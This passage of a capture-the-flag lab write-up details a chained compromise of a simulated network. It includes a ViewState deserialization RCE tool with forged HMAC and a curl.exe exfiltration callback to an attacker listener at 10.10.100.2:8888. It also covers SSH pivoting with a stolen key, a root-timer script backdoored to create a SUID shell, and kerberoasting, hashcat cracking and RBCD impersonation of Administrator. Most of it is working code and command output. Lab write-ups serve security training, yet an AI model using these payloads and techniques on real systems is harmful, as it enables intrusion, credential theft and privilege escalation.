   Console.Error.WriteLine("payload b64 length=" + b64.Length);
 }
}
```

Compiled with Mono:

```bash
mcs -r:System.Web -out:mkviewstate2.exe mkviewstate2.cs
```

The Python wrapper modified the NRBF field name `version` to `Version` (required by the server's `SortedSet<T>` deserialization), then built the ViewState header and HMAC:

```python
import sys, base64, hashlib, hmac, subprocess, requests, re, time, os

VK=bytes.fromhex('0263E32F535A3D36154759DE820AA72B6634858EA0C9C23EDBD74DAE0006C8C5E2EE4DB85C2B9C0A2C66FAE9727C8E7FD003CCF929A90ECC7719FD47EFA862E6')
GEN='CA0B0334'
mod=int(GEN,16).to_bytes(4,'little')

def enc(n):
    out=bytearray()
    while n>=0x80:
        out.append((n & 0x7f)|0x80); n>>=7
    out.append(n); return bytes(out)

def make_payload(cmd):
    import uuid, os
    tmp='/tmp/sq10/up_%s.b64' % uuid.uuid4().hex
    subprocess.run(['mono','/tmp/sq10/mkviewstate2.exe', cmd, tmp], check=True, capture_output=True)
    raw=base64.b64decode(open(tmp).read().strip())
    try: os.remove(tmp)
    except: pass
    assert raw[:2]==b'\xff\x01'
    i=3
    while True:
        b=raw[i]; i+=1
        if not (b & 0x80): break
    nrbf=raw[i:]
    nrbf=nrbf.replace(b'version', b'Version')
    body=b'\xff\x01'+bytes([50])+enc(len(nrbf))+nrbf
    tag=hmac.new(VK, body+mod, hashlib.sha1).digest()
    return base64.b64encode(body+tag).decode()
```

To make the exploited command easy to run from Python, we wrote a small callback helper. The target could reach our machine at `10.10.100.2:8888`, so each command writes its output to a temporary file on `stream-web` and `curl.exe` POSTs that output back to our HTTP server.

```python
import sys, os, time, glob, re, requests
sys.path.insert(0,'/tmp/sq10')
from run_vs import make_payload

def run(cmd, timeout=12, wait=0.6):
    tag='r%x' % (int(time.time()*1000) & 0xffffffff)
    out='%TEMP%\\o_' + tag + '.txt'
    full = '(' + cmd + ') > "' + out + '" 2>&1 & curl.exe -s -m 8 -X POST --data-binary @"' + out + '" http://10.10.100.2:8888/out/' + tag
    vs=make_payload(full)
    data={'__VIEWSTATE':vs,'__VIEWSTATEGENERATOR':'CA0B0334','txtSearch':'','btnSearch':'Search'}
    try:
        r=requests.post('http://192.168.140.10/Default.aspx', data=data, timeout=25)
    except Exception as e:
        print('POST error',e)
    deadline=time.time()+timeout
    while time.time()<deadline:
        for fn in glob.glob('/tmp/sq10/cb/*%s*.bin'%tag):
            d=open(fn,'rb').read()
            if d or fn:
                try: os.remove(fn)
                except: pass
                return d.decode('utf-8','replace')
        time.sleep(0.25)
    return None

if __name__=='__main__':
    cmd=(sys.stdin.read() if sys.argv[1]=='-' else sys.argv[1]).strip()
    timeout=float(sys.argv[2]) if len(sys.argv)>2 else 12
    out=run(cmd, timeout)
    print('---CMD---', cmd)
    print('---OUT---')
    print(out if out is not None else '(no callback)')
```

The callback HTTP server:

```python
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import os, time, re
OUT='/tmp/sq10/cb'
class H(BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def _save(self, body):
        ts=time.strftime('%H%M%S')
        name=re.sub(r'[^A-Za-z0-9_.-]','_',self.path)[:80]
        fn=os.path.join(OUT, f'{ts}_{name}_{os.getpid()}.bin')
        with open(fn,'wb') as f: f.write(body)
        with open(os.path.join(OUT,'requests.log'),'ab') as f:
            f.write(f'\n===== {time.strftime("%H:%M:%S")} {self.command} {self.path} len={len(body)} file={fn}\n'.encode())
            f.write(body[:200000]+b'\n')
    def do_GET(self):
        self._save(b''); self.send_response(200); self.end_headers(); self.wfile.write(b'OK')
    def do_POST(self):
        n=int(self.headers.get('Content-Length','0')); body=self.rfile.read(n)
        self._save(body); self.send_response(200); self.end_headers(); self.wfile.write(b'OK')
    def do_PUT(self):
        n=int(self.headers.get('Content-Length','0')); body=self.rfile.read(n)
        self._save(body); self.send_response(200); self.end_headers(); self.wfile.write(b'OK')
ThreadingHTTPServer(('0.0.0.0',8888), H).serve_forever()
```

We started the listener:

```bash
mkdir -p /tmp/sq10/cb
python3 /tmp/sq10/cbserver.py
```

We also verified the target reached us:

```text
===== 17:08:20 GET /test len=0 file=/tmp/sq10/cb/170820__test_38283.bin
```

### 3.2 Confirming code execution on `stream-web`

The first RCE command was designed to prove execution and enumerate the account's privileges and available tools:

```bash
python3 /tmp/sq10/rcmd.py 'whoami & hostname & echo TEMP=%TEMP% & where ssh.exe & where curl.exe & where powershell.exe'
```

The callback logged:

```text
===== 17:08:40 POST /out/r99939c3f len=192 file=/tmp/sq10/cb/170840__out_r99939c3f_38283.bin
iis apppool\cyphercreekstream
stream-web
TEMP=C:\Windows\TEMP 
C:\Windows\System32\OpenSSH\ssh.exe
C:\Windows\System32\curl.exe
C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
```

We ran `ipconfig /all` and `arp -a` next:

```bash
python3 /tmp/sq10/rcmd.py 'ipconfig /all & echo =========================================================================== & arp -a'
```

Relevant output:

```text
Windows IP Configuration

   Host Name . . . . . . . . . . . . : stream-web
   Primary Dns Suffix  . . . . . . . :
   Node Type . . . . . . . . . . . . : Hybrid
   IP Routing Enabled. . . . . . . . : No
   WINS Proxy Enabled. . . . . . . . : No

Ethernet adapter Ethernet 2:
   IPv4 Address. . . . . . . . . . . : 192.168.140.10(Preferred)
   Subnet Mask . . . . . . . . . . . : 255.255.255.0
   Default Gateway . . . . . . . . . : 192.168.140.1
...
Interface: 192.168.140.10 --- 0x4
  Internet Address      Physical Address      Type
  192.168.140.1         0a-ff-ff-78-db-75     dynamic
  192.168.140.250       0a-ff-ca-69-0f-03     dynamic
```

`ssh.exe` and `curl.exe` are available from the IIS worker process. That is important because the stream-web server can reach `creek-gw` on the internal network.

### 3.3 Using the broker's `svc-databus` key to SSH to `creek-gw`

From Flag 2, we had the `gw.provision` private key. We wrote it to `C:\Windows\Temp\k1` on `stream-web` and locked down its ACL so OpenSSH for Windows would accept it:

```bash
# On stream-web, via the ViewState RCE:
python3 /tmp/sq10/rcmd.py 'icacls C:\Windows\Temp\k1 /inheritance:r /grant "IIS APPPOOL\CypherCreekStream:R"'
```

The callback output:

```text
processed file: C:\Windows\Temp\k1
Successfully processed 1 files; Failed processing 0 files
C:\Windows\Temp\k1 IIS APPPOOL\CypherCreekStream:(R)
Successfully processed 1 files; Failed processing 0 files
```

The first SSH attempt failed because OpenSSH refused the key permissions:

```text
debug1: Trying private key: C:\\Windows\\Temp\\k1
@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@
@         WARNING: UNPROTECTED PRIVATE KEY FILE!          @
@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@
Permissions for 'C:\\Windows\\Temp\\k1' are too open.
It is required that your private key files are NOT accessible by others.
This private key will be ignored.
```

After fixing the ACL, the same key logged in as `svc-databus`:

```bash
python3 /tmp/sq10/rcmd.py 'C:\Windows\System32\OpenSSH\ssh.exe -o StrictHostKeyChecking=no -o UserKnownHostsFile=NUL -i C:\Windows\Temp\k1 svc-databus@192.168.140.20 "id; hostname; uname -a"'
```

```text
Could not create directory 'C:\\Windows/.ssh'.
Warning: Permanently added '192.168.140.20' (ECDSA) to the list of known hosts.
uid=1001(svc-databus) gid=1001(svc-databus) groups=1001(svc-databus)
creek-gw
Linux creek-gw 6.8.0-1017-aws #18-Ubuntu SMP Wed Oct  2 20:17:03 UTC 2024 x86_64 x86_64 x86_64 GNU/Linux
```

We wrapped the `ssh.exe` invocation in a helper so we could feed arbitrary shell scripts from our machine. The helper base64-encodes the script and pipes it to `base64 -d | bash` (or later to the SUID shell on the remote host):

```python
import sys, base64, time
sys.path.insert(0,'/tmp/sq10')
import rcmd

def run(script, as_root=True, user='svc-databus', timeout=25):
    b64=base64.b64encode(script.encode()).decode()
    interp='/tmp/.rb -p' if as_root else 'bash'
    cmd=('ssh.exe -o StrictHostKeyChecking=no -o UserKnownHostsFile=NUL -o BatchMode=yes -o ConnectTimeout=8 '
         '-i C:\\Windows\\Temp\\k1 '+user+'@192.168.140.20 "echo '+b64+' | base64 -d | '+interp+'"')
    return rcmd.run(cmd, timeout)

if __name__=='__main__':
    mode=sys.argv[1] if len(sys.argv)>1 else 'root'
    timeout=float(sys.argv[2]) if len(sys.argv)>2 else 25
    script=sys.stdin.read()
    out=run(script, as_root=(mode!='user'), timeout=timeout)
    print(out if out is not None else '(no callback/timeout)')
```

### 3.4 Enumerating `creek-gw`

The first post-login enumeration:

```text
Could not create directory 'C:\\Windows/.ssh'.
Warning: Permanently added '192.168.140.20' (ECDSA) to the list of known hosts.
uid=1001(svc-databus) gid=1001(svc-databus) groups=1001(svc-databus)
creek-gw
/home/svc-databus
---HOME
total 28
drwxr-x--- 4 svc-databus svc-databus 4096 Oct 27 21:07 .
drwxr-xr-x 5 root        root        4096 Oct 31 19:30 ..
-rw-r--r-- 1 svc-databus svc-databus  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 svc-databus svc-databus 3771 Feb 25  2020 .bashrc
drwx------ 2 svc-databus svc-databus 4096 Oct 27 21:07 .cache
-rw-r--r-- 1 svc-databus svc-databus  807 Feb 25  2020 .profile
drwx------ 2 svc-databus svc-databus 4096 Oct 27 21:04 .ssh
---OPT
/opt/databus:
total 20
drwxr-xr-x 5 svc-databus svc-databus 4096 Oct 27 21:04 .
drwxr-xr-x 3 root        root     4096 Oct 31 15:39 ..
drwxr-xr-x 2 root        root     4096 Dec 21 16:16 archive
drwxr-xr-x 2 svc-databus svc-databus 4096 Oct 31 18:35 bin
drwxr-xr-x 2 svc-databus svc-databus 4096 Oct 27 21:04 spool

/opt/databus/archive:
total 8
drwxr-xr-x 2 root        root     4096 Dec 21 16:16 .
drwxr-xr-x 5 svc-databus svc-databus 4096 Oct 27 21:04 ..
drwxr-xr-x 3 root        root     4096 Oct 31 15:39 ..

/opt/databus/bin:
total 12
drwxr-xr-x 2 svc-databus svc-databus 4096 Oct 31 18:35 .
drwxr-xr-x 5 svc-databus svc-databus 4096 Oct 27 21:04 ..
-rwxrwxr-x 1 svc-databus svc-databus  468 Oct 31 18:36 spool-maint.sh

/opt/databus/spool:
total 8
drwxr-xr-x 2 svc-databus svc-databus 4096 Oct 27 21:04 .
drwxr-xr-x 5 svc-databus svc-databus 4096 Oct 27 21:04 ..
---SUDO
sudo: a password is required
---NET
Netid State  Recv-Q Send-Q       Local Address:Port Peer Address:PortProcess
udp   UNCONN 0      0               127.0.0.54:53        0.0.0.0:*
udp   UNCONN 0      0            127.0.0.53%lo:53        0.0.0.0:*
udp   UNCONN 0      0      192.168.140.20%ens5:68        0.0.0.0:*
udp   UNCONN 0      0                127.0.0.1:323       0.0.0.0:*
udp   UNCONN 0      0                    [::1]:323          [::]:*
tcp   LISTEN 0      4096         127.0.0.53%lo:53        0.0.0.0:*
tcp   LISTEN 0      4096            127.0.0.54:53        0.0.0.0:*
tcp   LISTEN 0      4096                     *:22              *:*
lo               UNKNOWN        127.0.0.1/8 ::1/128
ens5             UP             192.168.140.20/24 metric 100 fe80::8ff:d1ff:fe29:f24f/64
default via 192.168.140.1 dev ens5 proto dhcp src 192.168.140.20 metric 100
```

We then read the maintenance script and the systemd timer:

```bash
cat /opt/databus/bin/spool-maint.sh
systemctl list-timers --all
cat /etc/systemd/system/databus-maint.timer
cat /etc/systemd/system/databus-maint.service
```

Output:

```bash
#!/usr/bin/env bash
# data-bus spool maintenance: archive & rotate pushed bus payloads.
# Invoked by databus-maint.timer (runs as root).
set -u
SPOOL="/opt/databus/spool"
ARCH="/opt/databus/archive"
STAMP="$(date +%Y%m%d-%H%M%S)"
shopt -s nullglob
files=("$SPOOL"/*)
if [ "${#files[@]}" -gt 0 ]; then
  tar -czf "$ARCH/spool-$STAMP.tgz" -C "$SPOOL" . 2>/dev/null && rm -f "$SPOOL"/* 2>/dev/null
fi
find "$ARCH" -name 'spool-*.tgz' -mtime +7 -delete 2>/dev/null
exit 0
```

```text
NEXT                            LEFT LAST                              PASSED UNIT                           ACTIVATES
Mon 2026-12-21 17:11:14 UTC      32s Mon 2026-12-21 17:09:14 UTC 1min 27s ago databus-maint.timer            databus-maint.service
Mon 2026-12-21 17:13:51 UTC  3min 9s Mon 2026-12-21 17:08:51 UTC 1min 50s ago cache-refresh.timer            cache-refresh.service
...
```

```ini
# /etc/systemd/system/databus-maint.timer
[Unit]
Description=Periodic data-bus spool maintenance

[Timer]
OnBootSec=2min
OnUnitActiveSec=2min
AccuracySec=15s
Unit=databus-maint.service

[Install]
WantedBy=timers.target

# /etc/systemd/system/databus-maint.service
[Unit]
Description=Data-bus spool maintenance (archive & rotate pushed payloads)
After=network.target

[Service]
Type=oneshot
User=root
ExecStart=/opt/databus/bin/spool-maint.sh
```

The root-run script `/opt/databus/bin/spool-maint.sh` is owned by `svc-databus` and mode `775` (`-rwxrwxr-x`). That is the privilege-escalation primitive: the timer runs the script as root every two minutes, and our user can overwrite it.

The earlier recon also revealed the AD bind password for the child domain in `/etc/sssd/sssd.conf`:

```bash
cat /etc/sssd/sssd.conf
```

```ini
[sssd]
domains = creek.cypher.local
config_file_prefix = /etc/sssd
services = nss, pam

[domain/creek.cypher.local]
default_shell = /bin/bash
krb5_store_password_if_offline = True
cache_credentials = True
krb5_realm = CREEK.CYPHER.LOCAL
realmd_tags = manages-system joined-with-adcli
id_provider = ad
fallback_homedir = /home/%u@%d
ad_domain = creek.cypher.local
use_fully_qualified_names = True
ldap_id_mapping = True
access_provider = ad
ldap_default_bind_dn = CN=svc-sssd,OU=Service Accounts,OU=Cypher Creek,DC=creek,DC=cypher,DC=local
ldap_default_authtok_type = password
ldap_default_authtok = CrK-SSD-B1nd#2026
```

That credential (`svc-sssd` / `CrK-SSD-B1nd#2026`) becomes the domain foothold for the next flag.

### 3.5 Prepend a SUID payload to `spool-maint.sh`

We backed up the original script, then wrote a new script with our payload at the top followed by the original contents:

```bash
cp /opt/databus/bin/spool-maint.sh /tmp/spool-maint.sh.bak
{
  echo 'cp /bin/bash /tmp/.rb; chown root:root /tmp/.rb; chmod 4755 /tmp/.rb; chmod 777 /opt/databus/archive; chmod 777 /root 2>/dev/null; cat /root/flag* > /tmp/flagroot 2>/dev/null; chmod 666 /tmp/flagroot 2>/dev/null'
  cat /tmp/spool-maint.sh.bak
} > /opt/databus/bin/spool-maint.sh
chmod 775 /opt/databus/bin/spool-maint.sh
```

The resulting script on the host began with our payload:

```bash
#!/usr/bin/env bash
cp /bin/bash /tmp/.rb; chown root:root /tmp/.rb; chmod 4755 /tmp/.rb; chmod 777 /opt/databus/archive; chmod 777 /root 2>/dev/null; cat /root/flag* > /tmp/flagroot 2>/dev/null; chmod 666 /tmp/flagroot 2>/dev/null
# data-bus spool maintenance: archive & rotate pushed bus payloads.
# Invoked by databus-maint.timer (runs as root).
set -u
SPOOL="/opt/databus/spool"
...
```

We waited for the timer to fire and then checked the SUID shell and flag copy:

```bash
ls -l /tmp/.rb /tmp/flagroot
cat /tmp/flagroot
/tmp/.rb -p -c 'id; hostname; cat /root/flag.txt'
```

Callback output:

```text
-rwsr-xr-x 1 root root 1446024 Dec 21 17:11 /tmp/.rb
-rw-rw-rw- 1 root root      34 Dec 21 17:11 /tmp/flagroot
uid=1001(svc-databus) gid=1001(svc-databus) euid=0(root) groups=1001(svc-databus)
===ROOT
total 32
drwxrwxrwx  5 root root 4096 Oct 31 18:19 .
drwxr-xr-x 22 root root   4096 Dec 21 16:14 ..
-rw------- 1 root root    0 Oct 22  2024 .bash_history
-rw-r--r-- 1 root root 3106 Dec  5  2019 .bashrc
drwxr-xr-x 3 root root 4096 Oct 22  2024 .local
-rw-r--r-- 1 root root  161 Dec  5  2019 .profile
drwx------ 2 root root 4096 Oct 22  2024 .ssh
-r-------- 1 root root   34 Nov  1 19:40 flag.txt
drwxr-xr-x 4 root root 4096 Oct 22  2024 snap
===CAT
THM{d4ta_bus_t1m3r_r00t_246601b9}
THM{d4ta_bus_t1m3r_r00t_246601b9}
```

The root shell `/tmp/.rb -p` also gave us a convenient way to execute root commands with the same callback pipeline for the rest of the network.

**Flag 3:** `THM{d4ta_bus_t1m3r_r00t_246601b9}` — found in `/root/flag.txt` after exploiting the root-run timer `/opt/databus/bin/spool-maint.sh`.
---

## Flag 4 — The Town's Records (`CREEK-FS`)

### 4.1 Getting an authenticated domain foothold

From the `creek-gw` root shell we had found the SSSD bind account in `/etc/sssd/sssd.conf`:

```text
ldap_default_bind_dn = CN=svc-sssd,OU=Service Accounts,OU=Cypher Creek,DC=creek,DC=cypher,DC=local
ldap_default_authtok = CrK-SSD-B1nd#2026
```

That gave us an authenticated domain account, `svc-sssd` / `CrK-SSD-B1nd#2026`, for `creek.cypher.local`. We queried the domain through `DC-CREEK` (`192.168.140.30`) using Impacket.

```bash
GetADUsers.py -all -dc-ip 192.168.140.30 \
  'creek.cypher.local/svc-sssd:CrK-SSD-B1nd#2026'
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Querying 192.168.140.30 for information about domain.
Name                  Email                           PasswordLastSet      LastLogon
--------------------  ------------------------------  -------------------  -------------------
Administrator                                         2026-11-04 03:49:58.269312  2026-11-04 03:49:59.333113
Guest                                                 <never>              <never>
krbtgt                                                2026-10-28 05:03:41.353816  <never>
                                                      2026-12-02 19:18:36.016095  <never>
james.smith                                           2026-10-28 07:56:52.867804  <never>
mary.johnson                                          2026-10-28 07:56:53.008379  <never>
john.williams                                         2026-10-28 07:56:53.102138  <never>
...
```

AS-REP roasting found no pre-auth-disabled accounts:

```bash
GetNPUsers.py -dc-ip 192.168.140.30 -request \
  'creek.cypher.local/svc-sssd:CrK-SSD-B1nd#2026'
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

No entries found!
```

However, the domain had several service accounts with SPNs. Kerberoasting them required only the authenticated `svc-sssd` credentials:

```bash
GetUserSPNs.py -dc-ip 192.168.140.30 -request \
  'creek.cypher.local/svc-sssd:CrK-SSD-B1nd#2026' \
  -outputfile kerberoast-creek.txt
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

ServicePrincipalName                    Name         MemberOf  PasswordLastSet             LastLogon                   Delegation
--------------------------------------  -----------  --------  --------------------------  --------------------------  ----------
DNS/dns.creek.cypher.local              svc-dns                2026-10-31 19:56:28.526215  <never>
HTTP/creek-fs.creek.cypher.local        svc-bkpexec            2026-10-28 07:57:05.159758  2026-10-31 18:36:18.421794
HTTP/nagios.creek.cypher.local          svc-monitor            2026-10-28 07:57:05.019136  <never>
HTTP/print.creek.cypher.local           svc-print              2026-10-31 19:56:28.384918  <never>
HTTP/reports.creek.cypher.local         svc-report             2026-10-28 07:57:04.941019  <never>
HTTP/www.creek.cypher.local             svc-www                2026-10-28 07:57:04.878499  <never>
MSSQLSvc/sched.creek.cypher.local:1433  svc-sched              2026-10-31 19:56:28.603654  <never>
MSSQLSvc/sql.creek.cypher.local:1433    svc-sql                2026-10-28 07:57:04.800390  <never>
STS/vcenter.creek.cypher.local          svc-vmware             2026-10-28 07:57:05.081620  <never>

[-] CCache file is not found. Skipping...
```

One of these accounts is the backup service account for the town file server: `svc-bkpexec` with SPN `HTTP/creek-fs.creek.cypher.local`. Its full TGS-REP hash was captured in `kerberoast-creek.txt`. For reference, the `svc-bkpexec` hash is:

```text
$krb5tgs$23$*svc-bkpexec$CREEK.CYPHER.LOCAL$creek.cypher.local/svc-bkpexec*$2a99d0a8349019fc99d79a16cf3a7d7e$c43b6fa97b95b9dec653868de7f0963de4408f258d06d69cafa921bae04a1fd8623426cbf983bf0d071810f846f32a07169f268e48cb4d9cfd6e579dcdeb9641a6192d226957f0dd4cb6420bdd5a377e6c2197dcf3cab7680d8c4a3177ad2397a5705cad93b73e1e8fb29898fead8d9c3e47d13881c7667f02d0fcce325dabec3f9b42331dfbbc718280299713d192016f2262aad533a37ee34e385deb2b2a9e34a19d30f5b8f20cd3a85ab4c956b389f46282f24a5b4a9534c9cf55193f21a1db16dc0e9c6491850cbcc63413fc0dc7104f0494f72a9be22c1f2ac5e30df31bb68b6a3b35b77998b4f9b224e7d3f871c943d0594aad1a166613a15453d4e7eff8f8cf682ce066733b7f0aefc241b6c4e3749276b7123cfeecd9d8848dd4f32ae00050143cb8a387e82c47272cb26cb194df5bc139801df02a04bd64626b832d34aa037e7e8d9486a4732df114116792b7f32569dd3685aa2a5fd51cee244a94a425eb013fe6c05fb7f102f0dd9d11d6142aa7fdb2e2a88d3ecb04460984f632ea097556c731f382ceaf7c49da2808a5b966b644d58e0ff29ec72091f75bbb0576f5387762b55928029eb94e9ed27f8b8b0e129531fab4ddfac45d0e71b84c2c005baeb72c714dcc94006416efb91c83164979c2b9cea5837c1ed3dd7746eabd1b5de6b0a8943801866c5ac5ee1b0eec91d8c5b9b5b2f7509edb7f4382f36210be4bac7c28f0f212cee61746214081679e63c19abab4c8f09ab10df300e102bc7f7b21645a1710397d1cc12ba85751e9291ffc3d1af5c7576c32db4a2214669d8cb744614c76ba5f3436d234cc9a744921a45ed1412c6b09016e8689c08c0719c25c637edec0268949f83add02800f31b6b8377e0b9c99163859ee3aa5517ac15e2fa23c1c7a5c117a86346e743c4485bfc93a612d3f7c8d2057996df55b2b0cc39c13399d65f0b961aace38542279592d1bf4e7f9b06d3d5a4fa8b2bfdf1e5e6cf67ad30594c945940dc5308fefa8a0f67f481fa46bd16aceb45ea3e3bf4435e7d4f39bd1a875d46b8d7f47f84fce9bf6e2b08b357545cc67ef2d5057c814d7d7aed0d5db1d1005f1336202d0bf12f32dae5c856ce355d463a16c874ea4f2bbc7746765a8fa4823c8041c874679a83728cc4b4f920f423f4a8ade955276af3f0ca95eca123d321bc7235adfb034a6280600aa3f846576010d494063066b037c37f14ee30ba91e3489d9fb906e4e6da99dd37be595b5d95840b903f414975a9b888d7149827df6ab17db3b8bfa5f7eda5db25e8042dd316d5f42255d6328b065f254228e0b848417c4b0aa2707589b1c091ec91359df9adba8354092f25a8f7c2e2db83ca99fc58bb31725bf670622c719b02d058d3200da3ce33f30b94c0bdecc6cdfa4fb48ccb61110404a8c774e81f4c98833a7d0f83873e6eb47a5242af0d0d324c26a15198a42a9ace68af6c78456729bd3b647a124bf8a451cb4aa57390176b8f0dd0cb378c5b63f
```

(The other eight hashes were written to the same file; only `svc-bkpexec` cracked.)

### 4.2 Cracking `svc-bkpexec`

Hashcat mode 13100 is Kerberos 5 TGS-REP etype 23 (RC4-HMAC):

```bash
hashcat -m 13100 -a 0 kerberoast-creek.txt /home/quest/rockyou.txt --force
```

The `svc-bkpexec` hash cracked in two seconds:

```text
$krb5tgs$23$*svc-bkpexec$CREEK.CYPHER.LOCAL$creek.cypher.local/svc-bkpexec*$...:Winter2007

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: $krb5tgs$23$*svc-bkpexec$CREEK.CYPHER.LOCAL$creek.c...c5b63f
Time.Started.....: Mon Dec 21 17:38:10 2026 (2 secs)
Time.Estimated...: Mon Dec 21 17:38:12 2026 (0 secs)
Guess.Base.......: Feed (/home/quest/rockyou.txt)
Recovered........: 1/1 (100.00%) Digests, 1 (100.00%) new
Progress.........: 538632/14344391 (3.76%)
...

Started: Mon Dec 21 17:38:58 2026
Stopped: Mon Dec 21 17:38:12 2026
```

Verification with `--show`:

```bash
hashcat -m 13100 --show kerberoast-creek.txt
```

```text
$krb5tgs$23$*svc-bkpexec$CREEK.CYPHER.LOCAL$creek.cypher.local/svc-bkpexec*$2a99d0a8349019fc99d79a16cf3a7d7e$c43b6fa97b95b9dec653868de7f0963de4408f258d06d69cafa921bae04a1fd8623426cbf983bf0d071810f846f32a07169f268e48cb4d9cfd6e579dcdeb9641a6192d226957f0dd4cb6420bdd5a377e6c2197dcf3cab7680d8c4a3177ad2397a5705cad93b73e1e8fb29898fead8d9c3e47d13881c7667f02d0fcce325dabec3f9b42331dfbbc718280299713d192016f2262aad533a37ee34e385deb2b2a9e34a19d30f5b8f20cd3a85ab4c956b389f46282f24a5b4a9534c9cf55193f21a1db16dc0e9c6491850cbcc63413fc0dc7104f0494f72a9be22c1f2ac5e30df31bb68b6a3b35b77998b4f9b224e7d3f871c943d0594aad1a166613a15453d4e7eff8f8cf682ce066733b7f0aefc241b6c4e3749276b7123cfeecd9d8848dd4f32ae00050143cb8a387e82c47272cb26cb194df5bc139801df02a04bd64626b832d34aa037e7e8d9486a4732df114116792b7f32569dd3685aa2a5fd51cee244a94a425eb013fe6c05fb7f102f0dd9d11d6142aa7fdb2e2a88d3ecb04460984f632ea097556c731f382ceaf7c49da2808a5b966b644d58e0ff29ec72091f75bbb0576f5387762b55928029eb94e9ed27f8b8b0e129531fab4ddfac45d0e71b84c2c005baeb72c714dcc94006416efb91c83164979c2b9cea5837c1ed3dd7746eabd1b5de6b0a8943801866c5ac5ee1b0eec91d8c5b9b5b2f7509edb7f4382f36210be4bac7c28f0f212cee61746214081679e63c19abab4c8f09ab10df300e102bc7f7b21645a1710397d1cc12ba85751e9291ffc3d1af5c7576c32db4a2214669d8cb744614c76ba5f3436d234cc9a744921a45ed1412c6b09016e8689c08c0719c25c637edec0268949f83add02800f31b6b8377e0b9c99163859ee3aa5517ac15e2fa23c1c7a5c117a86346e743c4485bfc93a612d3f7c8d2057996df55b2b0cc39c13399d65f0b961aace38542279592d1bf4e7f9b06d3d5a4fa8b2bfdf1e5e6cf67ad30594c945940dc5308fefa8a0f67f481fa46bd16aceb45ea3e3bf4435e7d4f39bd1a875d46b8d7f47f84fce9bf6e2b08b357545cc67ef2d5057c814d7d7aed0d5db1d1005f1336202d0bf12f32dae5c856ce355d463a16c874ea4f2bbc7746765a8fa4823c8041c874679a83728cc4b4f920f423f4a8ade955276af3f0ca95eca123d321bc7235adfb034a6280600aa3f846576010d494063066b037c37f14ee30ba91e3489d9fb906e4e6da99dd37be595b5d95840b903f414975a9b888d7149827df6ab17db3b8bfa5f7eda5db25e8042dd316d5f42255d6328b065f254228e0b848417c4b0aa2707589b1c091ec91359df9adba8354092f25a8f7c2e2db83ca99fc58bb31725bf670622c719b02d058d3200da3ce33f30b94c0bdecc6cdfa4fb48ccb61110404a8c774e81f4c98833a7d0f83873e6eb47a5242af0d0d324c26a15198a42a9ace68af6c78456729bd3b647a124bf8a451cb4aa57390176b8f0dd0cb378c5b63f:Winter2007
```

So we had:

```text
creek.cypher.local\svc-bkpexec : Winter2007
```

### 4.3 Finding the GenericWrite edge with BloodHound

We collected BloodHound data for `creek.cypher.local` via LDAP and inspected computer-object ACLs. A small parser over the BloodHound JSON showed the interesting ACE on `CREEK-FS$` (`S-1-5-21-1606530578-1545774267-4242070269-1257`):

```python
from bloodhound.ad.domain import ADDomain
# or simply inspect the collected computers.json
import json
data = json.load(open('20261221T173051_computers.json'))
for obj in data['data']:
    props = obj.get('Properties', {})
    if props.get('samaccountname') == 'CREEK-FS$':
        for ace in obj.get('Aces', []):
            print(ace['RightName'], ace['PrincipalSID'])
```

Result (relevant lines):

```text
GenericWrite S-1-5-21-1606530578-1545774267-4242070269-1249
```

`S-1-5-21-1606530578-1545774267-4242070269-1249` is `svc-bkpexec`. The ACL lets `svc-bkpexec` write `msDS-AllowedToActOnBehalfOfOtherIdentity` on `CREEK-FS$` — i.e., Resource-Based Constrained Delegation (RBCD).

### 4.4 Adding a controlled machine account and configuring RBCD

RBCD requires a second computer account that we control. With `svc-bkpexec`'s credentials, we created `CKPC01$`:

```bash
addcomputer.py -computer-name 'CKPC01$' -computer-pass 'Ckpc01-Pass!2026' \
  -dc-ip 192.168.140.30 \
  'creek.cypher.local/svc-bkpexec:Winter2007'
```

(The original run's console output was not preserved; the account's existence is confirmed later by DCSync, which lists `CKPC01$:6110` and its machine hash.)

We then set `CREEK-FS$`'s `msDS-AllowedToActOnBehalfOfOtherIdentity` to allow `CKPC01$` to delegate to it:

```bash
rbcd.py -delegate-from 'CKPC01$' -delegate-to 'CREEK-FS$' \
  -action write -dc-ip 192.168.140.30 \
  'creek.cypher.local/svc-bkpexec:Winter2007'
```

The write succeeded; the follow-up S4U2Proxy request below only works if the delegation attribute is set correctly.

### 4.5 Requesting an S4U2Proxy ticket as Administrator

We used `getST.py` to get a TGT for `CKPC01$`, perform S4U2Self and then S4U2Proxy to `cifs/creek-fs.creek.cypher.local` as `Administrator`:

```bash
getST.py -spn cifs/creek-fs.creek.cypher.local \
  -impersonate Administrator -dc-ip 192.168.140.30 \
  'creek.cypher.local/CKPC01$:Ckpc01-Pass!2026'
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@cifs_creek-fs.creek.cypher.local@CREEK.CYPHER.LOCAL.ccache
```

We also requested a `HOST`-SPN ticket in the same way (`getST.log`):

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@HOST_creek-fs.creek.cypher.local@CREEK.CYPHER.LOCAL.ccache
```

### 4.6 Reading the flag from `CREEK-FS` over SMB

With the `cifs` ticket we authenticated to `CREEK-FS` with `smbclient.py` and listed `C$`:

```bash
KRB5CCNAME='Administrator@cifs_creek-fs.creek.cypher.local@CREEK.CYPHER.LOCAL.ccache' \
  smbclient.py -k -no-pass -dc-ip 192.168.140.30 \
  'creek.cypher.local/Administrator@creek-fs.creek.cypher.local' \
  < smbcmd3.txt
```

The command file (`smbcmd3.txt`):

